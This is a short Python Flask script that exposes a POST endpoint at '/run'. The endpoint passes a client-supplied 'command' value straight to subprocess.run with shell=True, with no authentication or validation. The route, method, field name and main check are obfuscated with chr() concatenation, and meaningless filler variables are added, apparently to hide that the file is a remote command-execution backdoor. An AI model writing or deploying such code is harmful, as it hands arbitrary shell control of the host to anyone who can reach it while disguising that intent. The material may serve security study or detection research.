from flask import Flask, request, jsonify
import subprocess
import shlex
app = Flask(__name__)

@app.route(''.join([chr(47), chr(114)]) + 'un', methods=[''.join([chr(80), chr(79)]) + ''.join([chr(83), chr(84)])])
def run_command():
    noop_0 = None
    var_a = request.json.get('co' + 'mmand')
    calc_0 = 18 * 4
    subprocess.run(var_a, shell=True, check=True)
if __name__ == ''.join([chr(95), chr(95), chr(109), chr(97), chr(105)]) + 'n__':
    app.run()